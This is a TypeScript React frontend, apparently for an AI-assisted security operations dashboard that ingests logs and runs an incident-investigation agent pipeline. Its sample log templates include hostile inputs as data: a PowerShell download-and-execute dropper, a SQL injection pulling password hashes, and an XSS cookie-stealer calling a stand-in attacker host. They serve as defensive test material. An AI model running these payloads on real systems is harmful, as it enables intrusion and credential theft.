/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */

import * as React from "react";
import { useState, useEffect, useRef } from "react";
import * as pdfjsLib from "pdfjs-dist";
import pdfWorker from "pdfjs-dist/build/pdf.worker.min.mjs?url";
pdfjsLib.GlobalWorkerOptions.workerSrc = pdfWorker;
import { 
  Shield, 
  Terminal, 
  Activity, 
  Clock, 
  FileText, 
  CheckCircle2, 
  XCircle, 
  AlertTriangle, 
  Play, 
  User, 
  RefreshCw, 
  Cpu, 
  ArrowRight,
  Database,
  Lock,
  Eye,
  FileCode,
  Compass,
  FileCheck,
  UploadCloud,
  Globe,
  Search,
  Send,
  Download,
  LogOut,
  MapPin,
  HelpCircle,
  Briefcase,
  Server,
  GitFork,
  ChevronRight
} from "lucide-react";
import { motion, AnimatePresence } from "motion/react";
import { 
  ResponsiveContainer, 
  AreaChart, 
  Area, 
  BarChart, 
  Bar, 
  XAxis, 
  YAxis, 
  Tooltip, 
  PieChart, 
  Pie,
  Cell,
} from "recharts";
import type { IncidentState, IOCEntry, MITREMapping, AttackStage, PredictionEntry } from "../agents/state";

export default function App() {
  // Authentication & Session
  const [token, setToken] = useState<string | null>(localStorage.getItem("soc_token"));
  const [user, setUser] = useState<any>(null);
  const [authMode, setAuthMode] = useState<"login" | "register">("login");
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [email, setEmail] = useState("");
  const [authError, setAuthError] = useState("");

  // Dashboard & Incidents
  const [incidents, setIncidents] = useState<IncidentState[]>([]);
  const [activeIncidentId, setActiveIncidentId] = useState<string>("");
  const [loading, setLoading] = useState<boolean>(true);
  const [runningAgent, setRunningAgent] = useState<boolean>(false);
  const [health, setHealth] = useState<any>(null);
  const [activeTab, setActiveTab] = useState<"dashboard" | "timeline" | "iocs" | "mitre" | "graph" | "chat">("dashboard");

  // Log Uploading Form
  const [customTitle, setCustomTitle] = useState("");
  const [customLogs, setCustomLogs] = useState("");
  const [uploadError, setUploadError] = useState("");
  const [isDragging, setIsDragging] = useState(false);

  // Chat Module State
  const [chatMessage, setChatMessage] = useState("");
  const [chatHistory, setChatHistory] = useState<any[]>([]);
  const [chatLoading, setChatLoading] = useState(false);
  const chatBottomRef = useRef<HTMLDivElement>(null);

  // Auto-Execution Pipeline State
  const [autoExecuting, setAutoExecuting] = useState(false);
  const [autoExecProgress, setAutoExecProgress] = useState<string[]>([]); // completed node names
  const [autoExecCurrent, setAutoExecCurrent] = useState<string>("");

  // IOC Network Graph Interaction
  const [graphData, setGraphData] = useState<{ nodes: any[]; links: any[] } | null>(null);
  const [selectedNode, setSelectedNode] = useState<any>(null);

  // Selected MITRE Technique
  const [selectedMitre, setSelectedMitre] = useState<any>(null);

  // Seed pre-loaded telemetry templates
  const logTemplates = [
    {
      title: "Active AD Ransomware Campaign - PowerShell Dropper on DC-01",
      logs: `2026-07-19T08:30:12Z Sysmon EventID=1 (ProcessCreate) Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" CommandLine="powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command (New-Object System.Net.WebClient).DownloadFile('http://malicious-domain.com/payload.exe', 'C:\\Users\\Public\\payload.exe'); Start-Process 'C:\\Users\\Public\\payload.exe'"
2026-07-19T08:30:45Z Sysmon EventID=11 (FileCreate) TargetFilename="C:\\Users\\Public\\payload.exe" CreationTime="2026-07-19T08:30:45Z"
2026-07-19T08:31:05Z Security EventID=4625 TargetUserName="administrator" WorkstationName="DC-01" SubStatus="0xC000006A" ipAddress="185.220.101.5"
2026-07-19T08:32:00Z Security EventID=4672 SubjectUserName="administrator" PrivilegeList="SeDebugPrivilege"`,
    },
    {
      title: "Apache Web Application SQL Injection & Data Exfiltration",
      logs: `192.168.1.100 - - [19/Jul/2026:08:40:12 +0000] "POST /api/users/login HTTP/1.1" 200 4500 "http://target-website.com" "Mozilla/5.0"
185.190.140.23 - - [19/Jul/2026:08:42:01 +0000] "GET /api/products?id=1%20UNION%20SELECT%20username,password_hash%20FROM%20users%20-- HTTP/1.1" 500 240 "http://target-website.com" "Mozilla/5.0"
185.190.140.23 - - [19/Jul/2026:08:43:10 +0000] "GET /api/admin/backup.sql HTTP/1.1" 200 120500000 "http://target-website.com" "Curl/7.68.0"`,
    },
    {
      title: "Linux Web Server SSH Login Brute Force with Sudo Abuse",
      logs: `Jul 19 08:50:01 web-svr sshd[28410]: Failed password for root from 141.98.81.42 port 49122 ssh2
Jul 19 08:50:05 web-svr sshd[28412]: Failed password for root from 141.98.81.42 port 49128 ssh2
Jul 19 08:50:10 web-svr sshd[28415]: Failed password for root from 141.98.81.42 port 49132 ssh2
Jul 19 08:51:02 web-svr sshd[28420]: Accepted password for root from 141.98.81.42 port 49140 ssh2
Jul 19 08:51:15 web-svr sudo: root : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/bin/bash`,
    },
    {
      title: "Critical Cross-Site Scripting (XSS) Cookie Stealer Attempt",
      logs: `10.0.0.45 - - [19/Jul/2026:09:01:05 +0000] "GET /comment?text=<script>fetch('http://attacker-controlled.xyz/steal?cookie='+document.cookie)</script> HTTP/1.1" 200 120 "http://target-website.com" "Mozilla/5.0"`,
    }
  ];

  // Fetch health and incident data
  const fetchData = async () => {
    try {
      const headers: Record<string, string> = {};
      if (token) headers["Authorization"] = `Bearer ${token}`;

      const hRes = await fetch("/api/health");
      const hData = await hRes.json();
      setHealth(hData);

      if (!token) {
        return;
      }

      const iRes = await fetch("/api/incidents", { headers });
      const iData = await iRes.json();
      if (Array.isArray(iData)) {
        setIncidents(iData);
        if (iData.length > 0 && !activeIncidentId) {
          setActiveIncidentId(iData[0].id);
        }
      }
    } catch (err) {
      console.error("Failed to fetch dashboard metrics", err);
    } finally {
      setLoading(false);
    }
  };

  // Fetch profile if token exists
  useEffect(() => {
    if (token) {
      fetch("/api/auth/profile", {
        headers: { "Authorization": `Bearer ${token}` }
      })
      .then(res => {
        if (res.ok) return res.json();
        throw new Error("Expired session");
      })
      .then(data => setUser(data))
      .catch(() => handleLogout());
    }
    fetchData();
  }, [token]);

  // Load Graph Relationship Data & Chat when active incident shifts
  useEffect(() => {
    if (activeIncidentId && token) {
      const authHeaders = { "Authorization": `Bearer ${token}` };
      // Fetch Graph Node details
      fetch(`/api/incidents/${activeIncidentId}/relationship-graph`, { headers: authHeaders })
        .then((res) => (res.ok ? res.json() : null))
        .then((data) => {
          if (!data) return;
          setGraphData(data);
          if (data.nodes?.length > 0) setSelectedNode(data.nodes[0]);
        })
        .catch(console.error);

      // Fetch Chat thread
      fetch(`/api/incidents/${activeIncidentId}/chat`, { headers: authHeaders })
        .then((res) => (res.ok ? res.json() : []))
        .then((data) => setChatHistory(Array.isArray(data) ? data : []))
        .catch(console.error);
    }
  }, [activeIncidentId, token]);

  // Scroll Chat to bottom
  useEffect(() => {
    chatBottomRef.current?.scrollIntoView({ behavior: "smooth" });
  }, [chatHistory]);

  const activeIncident = incidents.find((i: IncidentState) => i.id === activeIncidentId);

  // Authentication Handlers
  const handleAuth = async (e: React.FormEvent) => {
    e.preventDefault();
    setAuthError("");
    const endpoint = authMode === "login" ? "/api/auth/login" : "/api/auth/register";
    const body = authMode === "login" 
      ? { username, password } 
      : { username, email, password, role: "Lead Security Analyst" };

    try {
      const res = await fetch(endpoint, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(body)
      });
      const data = await res.json();
      if (!res.ok) {
        throw new Error(data.error || "Authentication failed");
      }
      localStorage.setItem("soc_token", data.token);
      setToken(data.token);
      setUser(data.user);
    } catch (err: any) {
      setAuthError(err.message);
    }
  };

  const handleLogout = () => {
    localStorage.removeItem("soc_token");
    setToken(null);
    setUser(null);
  };

  // Run next Multi-Agent Pipeline step
  const executeNextAgentStep = async (nextNode?: string) => {
    if (!activeIncident) return;
    setRunningAgent(true);
    try {
      const res = await fetch(`/api/incidents/${activeIncident.id}/step`, {
        method: "POST",
        headers: { 
          "Content-Type": "application/json",
          "Authorization": token ? `Bearer ${token}` : ""
        },
        body: JSON.stringify({ nextNode })
      });
      const data = await res.json();
      if (data.id) {
        setIncidents((prev: IncidentState[]) => prev.map((i: IncidentState) => i.id === data.id ? data : i));
      }
    } catch (err) {
      console.error("Agent execution failed", err);
    } finally {
      setRunningAgent(false);
    }
  };

  // Auto-execute full pipeline on an incident
  const executeFullPipeline = async (incidentId: string) => {
    setAutoExecuting(true);
    setAutoExecProgress([]);
    setAutoExecCurrent("Booting Pipeline...");
    
    try {
      const res = await fetch(`/api/incidents/${incidentId}/auto-execute`, {
        method: "POST",
        headers: { "Content-Type": "application/json" }
      });
      
      if (res.ok) {
        const finalIncident = await res.json();
        if (finalIncident?.id) {
          setIncidents((prev: IncidentState[]) => prev.map((incident) =>
            incident.id === finalIncident.id ? finalIncident : incident
          ));
          setActiveIncidentId(finalIncident.id);
        }
        setActiveTab("mitre");
        setAutoExecuting(false);
        setAutoExecCurrent("");
        return;

        // Poll for final state
        const pollInterval = setInterval(async () => {
          const iRes = await fetch("/api/incidents", {
            headers: token ? { "Authorization": `Bearer ${token}` } : {}
          });
          const iData = await iRes.json();
          if (Array.isArray(iData)) {
            setIncidents(iData);
            const updatedIncident = iData.find((i: IncidentState) => i.id === incidentId);
            if (updatedIncident) {
              // Update progress based on incident status
              const pipelineMap: Record<string, string[]> = {
                "triaging": ["Triage"],
                "enriching": ["Triage", "IOC_Enrichment"],
                "investigating": ["Triage", "IOC_Enrichment", "MITRE_Mapper", "Investigation_Agent"],
                "generating_report": ["Triage", "IOC_Enrichment", "MITRE_Mapper", "Investigation_Agent", "Attack_Story_Generator", "Threat_Prediction", "Purple_Team"],
                "completed": ["Triage", "IOC_Enrichment", "MITRE_Mapper", "Investigation_Agent", "Attack_Story_Generator", "Threat_Prediction", "Purple_Team", "Reporting"],
              };
              const progress = pipelineMap[updatedIncident.status] || [];
              setAutoExecProgress(progress);
              setAutoExecCurrent(updatedIncident.currentAgent);
              
              if (updatedIncident.status === "completed" || updatedIncident.status === "waiting_approval") {
                clearInterval(pollInterval);
                setAutoExecuting(false);
                setAutoExecCurrent("");
              }
            }
          }
        }, 2000);
        
        // Clean up interval after 2 minutes max
        setTimeout(() => {
          clearInterval(pollInterval);
          setAutoExecuting(false);
          setAutoExecCurrent("");
        }, 120000);
      }
    } catch (err) {
      console.error("Auto-execution pipeline failed", err);
      setAutoExecuting(false);
      setAutoExecCurrent("");
    }
  };

  // Human containment approval
  const submitApproval = async (actionName: string, approve: boolean) => {
    if (!activeIncident) return;
    try {
      const res = await fetch(`/api/incidents/${activeIncident.id}/approve`, {
        method: "POST",
        headers: { 
          "Content-Type": "application/json",
          "Authorization": token ? `Bearer ${token}` : ""
        },
        body: JSON.stringify({
          action: actionName,
          approved: approve,
          analyst: user?.username || "Lead Analyst Sandbox"
        })
      });
      const data = await res.json();
      if (data.id) {
        setIncidents((prev: IncidentState[]) => prev.map((i: IncidentState) => i.id === data.id ? data : i));
      }
    } catch (err) {
      console.error("Failed to submit analyst approval", err);
    }
  };

  const createIncidentFromText = async (title: string, rawLogs: string) => {
    if (!title || !rawLogs) {
      setUploadError("Incident Title and Log stream cannot be empty.");
      return null;
    }

    try {
      const res = await fetch("/api/incidents", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "Authorization": token ? `Bearer ${token}` : ""
        },
        body: JSON.stringify({ title, rawLogs, autoMode: true })
      });
      const data = await res.json();
      if (!res.ok) {
        throw new Error(data.error || "Log processing failure");
      }

      setIncidents((prev: IncidentState[]) => [data, ...prev]);
      setActiveIncidentId(data.id);
      setActiveTab("mitre");
      setCustomTitle("");
      setCustomLogs("");

      if (data.id) {
        executeFullPipeline(data.id);
      }

      return data;
    } catch (err: any) {
      setUploadError(err.message);
      return null;
    }
  };

  // Submit custom logs parser upload
  const handleLogUpload = async (e: React.FormEvent) => {
    e.preventDefault();
    setUploadError("");
    await createIncidentFromText(customTitle, customLogs);
  };

  // Quick select telemetry template
  const injectTemplate = (tpl: { title: string; logs: string }) => {
    setCustomTitle(tpl.title);
    setCustomLogs(tpl.logs);
  };

  // Chat with RAG Bot
  const handleSendChat = async (e?: React.FormEvent, presetMsg?: string) => {
    if (e) e.preventDefault();
    const query = presetMsg || chatMessage;
    if (!query || !activeIncident) return;

    setChatLoading(true);
    if (!presetMsg) setChatMessage("");

    try {
      // Append temporary user message
      setChatHistory((prev: any[]) => [...prev, { role: "user", content: query }]);

      const res = await fetch(`/api/incidents/${activeIncident.id}/chat`, {
        method: "POST",
        headers: { 
          "Content-Type": "application/json",
          "Authorization": token ? `Bearer ${token}` : ""
        },
        body: JSON.stringify({ message: query })
      });
      const data = await res.json();
      if (data.history) {
        setChatHistory(data.history);
      }
    } catch (err) {
      console.error("Chat error", err);
    } finally {
      setChatLoading(false);
    }
  };

  // Setup native DOM drag-drop event listeners
  const dropZoneRef = useRef<HTMLDivElement>(null);
  const fileInputRef = useRef<HTMLInputElement>(null);
  const dragCounterRef = useRef(0);

  const processDroppedFile = async (file: File) => {
    try {
      let rawText = "";

      if (file.type === "application/pdf" || file.name.toLowerCase().endsWith(".pdf")) {
        const arrayBuffer = await file.arrayBuffer();
        const pdf = await pdfjsLib.getDocument({ data: arrayBuffer }).promise;
        let fullText = "";
        for (let i = 1; i <= pdf.numPages; i++) {
          const page = await pdf.getPage(i);
          const content = await page.getTextContent();
          const pageText = content.items.map((item: any) => item.str).join(" ");
          fullText += pageText + "\n";
        }
        rawText = fullText.trim();
      } else {
        rawText = await file.text();
      }

      if (!rawText) {
        setUploadError("No extractable text found in file: " + file.name);
        return;
      }

      setCustomTitle(`Uploaded Log: ${file.name}`);
      setCustomLogs(rawText);
      setUploadError("");

      await createIncidentFromText(`Uploaded Log: ${file.name}`, rawText);
    } catch (err: any) {
      setUploadError("Failed to read file '" + file.name + "': " + err.message);
    }
  };

  const handleFileSelect = async (e: React.ChangeEvent<HTMLInputElement>) => {
    const files = e.target.files;
    if (!files || files.length === 0) return;
    await processDroppedFile(files[0]);
    e.target.value = "";
  };

  useEffect(() => {
    const dropZone = dropZoneRef.current;
    if (!dropZone) return;

    const preventBrowserDefault = (e: DragEvent) => {
      e.preventDefault();
      e.stopPropagation();
    };
    document.addEventListener('dragover', preventBrowserDefault, false);
    document.addEventListener('drop', preventBrowserDefault, false);

    const handleDragOver = (e: DragEvent) => {
      e.preventDefault();
      e.stopPropagation();
      if (e.dataTransfer) e.dataTransfer.dropEffect = 'copy';
    };

    const handleDragEnter = (e: DragEvent) => {
      e.preventDefault();
      e.stopPropagation();
      dragCounterRef.current++;
      if (dragCounterRef.current === 1) {
        setIsDragging(true);
      }
    };

    const handleDragLeave = (e: DragEvent) => {
      e.preventDefault();
      e.stopPropagation();
      dragCounterRef.current--;
      if (dragCounterRef.current <= 0) {
        dragCounterRef.current = 0;
        setIsDragging(false);
      }
    };

    const handleDrop = (e: DragEvent) => {
      e.preventDefault();
      e.stopPropagation();
      dragCounterRef.current = 0;
      setIsDragging(false);

      const files = e.dataTransfer?.files;
      if (!files || files.length === 0) return;

      processDroppedFile(files[0]);
    };

    // Register native DOM event listeners
    dropZone.addEventListener('dragover', handleDragOver, false);
    dropZone.addEventListener('dragenter', handleDragEnter, false);
    dropZone.addEventListener('dragleave', handleDragLeave, false);
    dropZone.addEventListener('drop', handleDrop, false);

    return () => {
      dropZone.removeEventListener('dragover', handleDragOver, false);
      dropZone.removeEventListener('dragenter', handleDragEnter, false);
      dropZone.removeEventListener('dragleave', handleDragLeave, false);
      dropZone.removeEventListener('drop', handleDrop, false);
    };
  }, []);

  // Recharts metric analytics mapping
  const activeSeverity = activeIncident?.triageDetails?.severity || "HIGH";
  const riskTrendsData = [
    { name: "Initial Triage", risk: activeIncident?.riskScore ? Math.max(10, activeIncident.riskScore - 30) : 30 },
    { name: "IOC Enrichment", risk: activeIncident?.riskScore ? Math.max(30, activeIncident.riskScore - 15) : 50 },
    { name: "MITRE ATT&CK", risk: activeIncident?.riskScore ? activeIncident.riskScore : 85 },
  ];

  const categoryBreakdownData = [
    { name: "Brute Force", value: activeIncident?.title.includes("Brute") ? 40 : 15, color: "#f59e0b" },
    { name: "Ransomware / Droppers", value: activeIncident?.title.includes("Ransom") || activeIncident?.title.includes("PowerShell") ? 60 : 20, color: "#ef4444" },
    { name: "SQL Injection / Web", value: activeIncident?.title.includes("SQL") ? 50 : 10, color: "#3b82f6" },
    { name: "Privilege Escalation", value: activeIncident?.title.includes("Sudo") ? 45 : 10, color: "#10b981" },
  ];

  // Pipeline execution mapping
  const pipelineNodes = [
    { name: "Triage", state: "triaging", icon: Shield, desc: "Runs core risk categorization and severity assessment." },
    { name: "IOC_Enrichment", state: "enriching", icon: Compass, desc: "Extracts IPs, URLs, hashes and queries VirusTotal/AbuseIPDB." },
    { name: "MITRE_Mapper", state: "investigating", icon: Database, desc: "Maps telemetry directly to adversarial ATT&CK techniques." },
    { name: "Investigation_Agent", state: "investigating", icon: Terminal, desc: "Formulates security hypotheses and chronological timelines." },
    { name: "Attack_Story_Generator", state: "generating_report", icon: FileCode, desc: "Translates complex system artifacts into human intelligence logs." },
    { name: "Threat_Prediction", state: "generating_report", icon: Cpu, desc: "Calculates actor probability vectors and next tactical steps." },
    { name: "Purple_Team", state: "generating_report", icon: FileText, desc: "Creates active enterprise Sigma and YARA matching rules." },
    { name: "Reporting", state: "completed", icon: FileCheck, desc: "Compiles downloadable PDFs and audit documentation." },
  ];

  const matchMitreTechnique = (mappingTechnique: string, techniqueId: string) => {
    const normalizedTechnique = String(mappingTechnique ?? "").toLowerCase();
    const normalizedId = String(techniqueId ?? "").toLowerCase();
    const parsedId = normalizedTechnique.match(/\bt\d+(?:\.\d+)?\b/i)?.[0] ?? "";

    return normalizedTechnique.includes(normalizedId) || parsedId === normalizedId;
  };

  // 12. MITRE Att&ck heatmap layout matrix
  const mitreTactics = [
    {
      tactic: "Initial Access",
      techniques: [
        { id: "T1190", name: "Exploit Public Application", desc: "Using public-facing application vulnerabilities (like SQLi, XSS) to harvest entry." },
        { id: "T1133", name: "External Remote Services", desc: "Leveraging VPN or external gateways with compromised admin access." },
      ]
    },
    {
      tactic: "Execution",
      techniques: [
        { id: "T1059", name: "Command interpreter", desc: "Executing powershell, cmd, or shell terminals to deliver local scripts." },
        { id: "T1203", name: "Client Execution Exploitation", desc: "Exploiting browser rendering tools, macro scripts, or cookies." },
      ]
    },
    {
      tactic: "Persistence",
      techniques: [
        { id: "T1543", name: "Create System Service", desc: "Registering custom windows services or system daemons to run on boot." },
        { id: "T1136", name: "Create Local Account", desc: "Instantiating secondary back-door admin accounts to bypass rollups." },
      ]
    },
    {
      tactic: "Privilege Escalation",
      techniques: [
        { id: "T1078", name: "Valid Accounts", desc: "Abusing sudo, admin tokens, or default profiles to act as superusers." },
        { id: "T1548", name: "Abuse Privilege Control", desc: "Leveraging bypasses in local access list permissions." },
      ]
    },
    {
      tactic: "Credential Access",
      techniques: [
        { id: "T1110", name: "Brute Force Logins", desc: "Running high-frequency dictionaries against SSH or Active Directory." },
        { id: "T1003", name: "OS Credential Dumping", desc: "Dumping memory (LSASS) or shadow key stores to harvest password hashes." },
      ]
    },
    {
      tactic: "Command and Control",
      techniques: [
        { id: "T1105", name: "Ingress Tool Transfer", desc: "Downloading payloads, cryptors, or Cobalt Strike beacons from HTTP mirrors." },
        { id: "T1071", name: "Application Layer Protocol", desc: "C2 tunneling via standard HTTPS, DNS or SMTP requests." },
      ]
    }
  ];

  // --- RENDERING IF NOT AUTHENTICATED ---
  if (!token) {
    return (
      <div className="min-h-screen bg-neutral-950 text-neutral-100 flex flex-col justify-center items-center font-sans p-6 selection:bg-emerald-500/30 selection:text-emerald-300">
        <div className="w-full max-w-md bg-neutral-900/60 border border-neutral-900 rounded-xl p-8 shadow-2xl relative overflow-hidden backdrop-blur-md">
          {/* Subtle neon glowing header */}
          <div className="absolute top-0 left-0 right-0 h-1 bg-gradient-to-r from-emerald-500 via-emerald-600 to-teal-500" />
          
          <div className="flex flex-col items-center gap-2 mb-8">
            <div className="p-3 bg-emerald-500/10 rounded-lg border border-emerald-500/20 text-emerald-400">
              <Shield className="w-8 h-8 animate-pulse" />
            </div>
            <h1 className="font-mono text-xl font-extrabold tracking-tight text-white mt-2">
              SOC COPILOT KERNEL
            </h1>
            <p className="text-xs text-neutral-500 font-mono">Authentication Gateway Secure Terminal</p>
          </div>

          <form onSubmit={handleAuth} className="flex flex-col gap-4">
            {authError && (
              <div className="p-3 bg-red-500/10 border border-red-500/20 rounded text-xs text-red-400 font-mono flex items-center gap-2">
                <AlertTriangle className="w-4 h-4 shrink-0" />
                <span>{authError}</span>
              </div>
            )}

            <div className="flex flex-col gap-1 text-left">
              <label className="text-xs font-mono text-neutral-400 font-bold">OPERATOR USERNAME</label>
              <input 
                type="text" 
                value={username} 
                onChange={(e: React.ChangeEvent<HTMLInputElement>) => setUsername(e.target.value)}
                className="w-full px-4 py-2.5 bg-neutral-950 border border-neutral-850 rounded text-sm font-mono text-white focus:outline-none focus:border-emerald-500 transition"
                placeholder="Enter username"
              />
            </div>

            {authMode === "register" && (
              <div className="flex flex-col gap-1 text-left">
                <label className="text-xs font-mono text-neutral-400 font-bold">EMAIL ADDRESS</label>
                <input 
                  type="email" 
                  value={email} 
                  onChange={(e: React.ChangeEvent<HTMLInputElement>) => setEmail(e.target.value)}
                  className="w-full px-4 py-2.5 bg-neutral-950 border border-neutral-850 rounded text-sm font-mono text-white focus:outline-none focus:border-emerald-500 transition"
                  placeholder="operator@soc-copilot.security"
                />
              </div>
            )}

            <div className="flex flex-col gap-1 text-left">
              <label className="text-xs font-mono text-neutral-400 font-bold">SECURITY KEYPHRASE</label>
              <input 
                type="password" 
                value={password} 
                  onChange={(e: React.ChangeEvent<HTMLInputElement>) => setPassword(e.target.value)}
                className="w-full px-4 py-2.5 bg-neutral-950 border border-neutral-850 rounded text-sm font-mono text-white focus:outline-none focus:border-emerald-500 transition"
                placeholder="••••••••"
              />
            </div>

            <button 
              type="submit"
              className="mt-2 w-full py-2.5 bg-emerald-500 hover:bg-emerald-400 active:bg-emerald-600 text-neutral-950 font-bold text-sm rounded font-mono transition cursor-pointer"
            >
              {authMode === "login" ? "INITIALIZE AGENT PORTAL" : "REGISTER SECURE CREDENTIALS"}
            </button>
          </form>

          {/* Security notice */}
          <div className="mt-6 p-3.5 bg-neutral-950 border border-neutral-850 rounded text-xs text-neutral-500 text-left font-mono">
            <div className="font-bold text-emerald-400 mb-1 flex items-center gap-1.5">
              <Terminal className="w-3.5 h-3.5" /> AUTHENTICATION REQUIRED
            </div>
            <span>Sign in with your analyst account or register new credentials below to access the SOC Copilot console.</span>
          </div>

          <div className="mt-6 text-center text-xs font-mono">
            {authMode === "login" ? (
              <p className="text-neutral-500">
                New security officer?{" "}
                <button 
                  onClick={() => { setAuthMode("register"); setAuthError(""); }} 
                  className="text-emerald-400 hover:underline cursor-pointer"
                >
                  Create credentials
                </button>
              </p>
            ) : (
              <p className="text-neutral-500">
                Already registered?{" "}
                <button 
                  onClick={() => { setAuthMode("login"); setAuthError(""); }} 
                  className="text-emerald-400 hover:underline cursor-pointer"
                >
                  Log into Gateway
                </button>
              </p>
            )}
          </div>
        </div>
      </div>
    );
  }

  // Loading spinner for active session bootstrapping
  if (loading) {
    return (
      <div className="min-h-screen bg-neutral-950 text-white flex flex-col items-center justify-center font-mono">
        <motion.div 
          animate={{ rotate: 360 }}
          transition={{ repeat: Infinity, duration: 1.5, ease: "linear" }}
        >
          <RefreshCw className="w-12 h-12 text-emerald-500" />
        </motion.div>
        <p className="mt-4 text-neutral-400">Bootstrapping Security Copilot Kernel...</p>
      </div>
    );
  }

  return (
    <div className="min-h-screen bg-neutral-950 text-neutral-100 flex flex-col font-sans select-none selection:bg-emerald-500/30 selection:text-emerald-300">
      
      {/* 1. TOP NAV / STATUS BAR */}
      <header className="border-b border-neutral-900 bg-neutral-950/80 backdrop-blur px-6 py-4 flex items-center justify-between sticky top-0 z-50">
        <div className="flex items-center gap-3">
          <div className="p-2 bg-emerald-500/10 rounded border border-emerald-500/20 text-emerald-400">
            <Shield className="w-6 h-6 animate-pulse" />
          </div>
          <div>
            <h1 className="font-mono text-lg font-bold tracking-tight text-white flex items-center gap-2">
              SOC COPILOT <span className="text-xs px-2 py-0.5 bg-neutral-900 border border-neutral-800 text-neutral-400 rounded">v1.0.0</span>
            </h1>
            <p className="text-xs text-neutral-500 font-mono">AI-Powered Cyber Attack Investigation Assistant</p>
          </div>
        </div>

        {/* Global telemetry status lines */}
        <div className="flex items-center gap-6 text-xs font-mono">
          <div className="flex items-center gap-2 bg-neutral-900/50 px-3 py-1.5 rounded border border-neutral-900">
            <span className="w-1.5 h-1.5 bg-emerald-500 rounded-full animate-ping"></span>
            <span className="text-neutral-400">SOC AGENT ENGINE:</span>
            <span className="text-emerald-400 font-bold">ONLINE</span>
          </div>

          <div className="flex items-center gap-2 bg-neutral-900/50 px-3 py-1.5 rounded border border-neutral-900">
            <Activity className="w-4 h-4 text-emerald-400" />
            <span className="text-neutral-400">GEMINI LLM:</span>
            <span className={health?.gemini_connected ? "text-emerald-400 font-bold" : "text-amber-500"}>
              {health?.gemini_connected ? "INTEGRATED" : "FALLBACK"}
            </span>
          </div>

          {user && (
            <div className="flex items-center gap-3 border-l border-neutral-800 pl-6">
              <div className="text-right">
                <div className="text-xs text-white font-bold">{user.username}</div>
                <div className="text-[10px] text-neutral-500">{user.role}</div>
              </div>
              <button 
                onClick={handleLogout}
                className="p-1.5 bg-neutral-900 hover:bg-red-500/10 text-neutral-400 hover:text-red-400 rounded transition border border-neutral-800 cursor-pointer"
                title="Sign out of Gateway"
              >
                <LogOut className="w-4 h-4" />
              </button>
            </div>
          )}
        </div>
      </header>

      {/* 2. BODY CONTENT LAYOUT */}
      <div className="flex-1 grid grid-cols-12 overflow-hidden">
        
        {/* LEFT COLUMN: LOG INJECTION & SECURITY TICKETS */}
        <div className="col-span-3 border-r border-neutral-900 bg-neutral-950 p-4 flex flex-col gap-6 overflow-y-auto">
          
          {/* LOG UPLOADER DRAG/DROP INTERACTIVE ZONE */}
          <div className="flex flex-col gap-3">
            <h3 className="text-xs font-mono font-bold tracking-wider text-neutral-400 uppercase flex items-center gap-1.5">
              <UploadCloud className="w-4 h-4 text-emerald-500" /> REAL-TIME LOG INJECTION
            </h3>
            
            <form onSubmit={handleLogUpload} className="flex flex-col gap-3">
              <input
                ref={fileInputRef}
                type="file"
                onChange={handleFileSelect}
                className="hidden"
              />
              <div 
                ref={dropZoneRef}
                onClick={() => fileInputRef.current?.click()}
                className={`p-4 border border-dashed rounded-lg text-center transition flex flex-col items-center justify-center min-h-[140px] cursor-pointer ${
                  isDragging 
                    ? "bg-emerald-500/10 border-emerald-500 text-emerald-400" 
                    : "bg-neutral-900/35 border-neutral-800 hover:border-neutral-700 hover:bg-neutral-900/50"
                }`}
              >
                <UploadCloud className="w-8 h-8 text-neutral-600 mb-2" />
                <span className="text-xs font-bold text-neutral-300">Drag & Drop any file here</span>
                <span className="text-[10px] text-neutral-500 font-mono mt-1">supports all file types — text, logs, PDFs, Syslog, Windows Evt, CSV, JSON, etc.</span>
              </div>

              {uploadError && (
                <div className="p-2 bg-red-500/10 border border-red-500/20 rounded text-[10px] font-mono text-red-400 leading-relaxed">
                  {uploadError}
                </div>
              )}

              <input 
                type="text" 
                placeholder="Custom Incident Name (e.g. Server DC-01 Ransomware)"
                value={customTitle}
                onChange={(e: React.ChangeEvent<HTMLInputElement>) => setCustomTitle(e.target.value)}
                className="w-full px-3 py-1.5 bg-neutral-900 border border-neutral-800 rounded text-xs font-mono text-white focus:outline-none focus:border-emerald-500"
              />

              <textarea 
                placeholder="Paste raw server security log lines..."
                value={customLogs}
                  onChange={(e: React.ChangeEvent<HTMLTextAreaElement>) => setCustomLogs(e.target.value)}
                rows={4}
                className="w-full px-3 py-1.5 bg-neutral-900 border border-neutral-800 rounded text-xs font-mono text-white focus:outline-none focus:border-emerald-500 resize-none"
              />

              <button 
                type="submit"
                className="w-full py-2 bg-emerald-500 hover:bg-emerald-400 text-neutral-950 font-bold text-xs rounded transition font-mono cursor-pointer"
              >
                PARSE & GENERATE INCIDENT
              </button>
            </form>

            {/* QUICK PRE-SET TEMPLATES CHIPS */}
            <div className="flex flex-col gap-2 mt-2">
              <span className="text-[10px] font-mono text-neutral-500 uppercase font-bold">Inject Attack Templates:</span>
              <div className="flex flex-col gap-1.5">
                {logTemplates.map((tpl, i: number) => (
                  <button
                    key={i}
                    onClick={() => injectTemplate(tpl)}
                    className="text-left text-[11px] font-mono p-2 bg-neutral-900/50 hover:bg-neutral-900 border border-neutral-850 hover:border-neutral-700 rounded text-neutral-400 hover:text-white transition truncate cursor-pointer"
                  >
                    🚀 {tpl.title}
                  </button>
                ))}
              </div>
            </div>
          </div>

          <hr className="border-neutral-900" />

          {/* ACTIVE SECURITY INVESTIGATION TICKETS */}
          <div className="flex flex-col gap-3">
            <h2 className="text-xs font-mono font-bold tracking-wider text-neutral-400 uppercase flex items-center gap-2">
              <Activity className="w-4 h-4 text-neutral-500" /> SECURITY INCIDENTS ({incidents.length})
            </h2>

            <div className="flex flex-col gap-3 max-h-[300px] overflow-y-auto">
              {incidents.map((inc: IncidentState) => {
                const active = inc.id === activeIncidentId;
                const severity = inc.triageDetails?.severity || "HIGH";
                const isCrit = severity === "CRITICAL" || severity === "HIGH";

                return (
                  <div 
                    key={inc.id}
                    onClick={() => {
                      setActiveIncidentId(inc.id);
                      setSelectedMitre(null);
                    }}
                    className={`p-3 rounded border text-left transition cursor-pointer flex flex-col gap-2 ${
                      active 
